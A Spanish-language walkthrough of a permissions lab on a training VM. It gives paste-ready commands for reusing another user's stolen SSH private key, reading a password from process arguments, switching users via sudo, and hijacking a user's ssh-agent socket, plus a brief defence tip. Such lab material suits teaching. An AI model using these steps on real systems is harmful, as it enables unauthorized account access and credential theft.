# A1 - Permisos

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Todo esto necesita la VM levantada (`10.168.192.7`). Asumo que estás en `~/Descargas` en
> Kali (ahí tenés las claves), por eso van sin prefijo. No hay nada precalculable offline.

---

## 1. SSH Login

📍 **Kali, en `~/Descargas`**

```bash
chmod 0600 alice_ecdsa
ssh -p 2261 -i alice_ecdsa alice@10.168.192.7
```

---

## 2. Private Key Ajena

📍 **Kali** → conectate como alice:

```bash
ssh -p 2261 -i alice_ecdsa alice@10.168.192.7
```

📍 **Ya conectado como `alice@VM`** — buscar dentro de `/home` una clave de otro usuario:

```bash
cd /home
ls
cd bob
ls -lah
```

Aparece `bob_ecdsa` en la carpeta de Bob.

```bash
# Opción 1: SSH directo desde la sesión de Alice (seguís en alice@VM)
ssh -p 2261 -i bob_ecdsa bob@10.168.192.7
```

```bash
# Opción 2: copiarla a Kali primero — 📍 esto sí es en Kali, en ~/Descargas
scp -P 2261 -i alice_ecdsa alice@10.168.192.7:/home/bob/bob_ecdsa .
chmod 0600 bob_ecdsa
ssh -p 2261 -i bob_ecdsa bob@10.168.192.7
```

---

## 3. Hardcoding

📍 **Kali, en `~/Descargas`**

```bash
ssh -p 2261 -i alice_ecdsa alice@10.168.192.7
```

📍 **Ya conectado como `alice@VM`**:

```bash
ps
```

Buscar un proceso de login con la password de Charlie visible en los argumentos (algo como `/bin/mylogin.sh --user=charlie --password=...`):

📍 **Kali** → nueva conexión como charlie (no hace falta salir de la sesión de alice, podés abrir otra pestaña):

```bash
ssh -p 2261 charlie@10.168.192.7
# ingresar la password encontrada en ps
```

---

## 4. Movimiento Lateral

📍 **Kali, en `~/Descargas`**

```bash
ssh -p 2261 charlie@10.168.192.7
```

📍 **Ya conectado como `charlie@VM`**:

```bash
sudo su - darleen
```

---

## 5. SSH Hijacking

📍 **Kali, en `~/Descargas`**

```bash
ssh -p 2261 charlie@10.168.192.7
```

📍 **Ya conectado como `charlie@VM`**:

```bash
sudo su darleen          # sin "-", para no limpiar el entorno

ps aux | grep ssh-agent  # confirmar que hay un agente de darleen corriendo
find /tmp -user darleen  # buscar el socket, ej: /tmp/ssh-XXXXXX/agent.NNN

SSH_AUTH_SOCK=/tmp/ssh-XXXXXX/agent.NNN ssh-add -l          # ver qué claves tiene cargadas
SSH_AUTH_SOCK=/tmp/ssh-XXXXXX/agent.NNN ssh -p 2261 ci-builder@10.168.192.7
```

Defensa: `ssh-add -c` (pide confirmación por uso), `-t <segundos>` (expira), `-x` (agente con password).
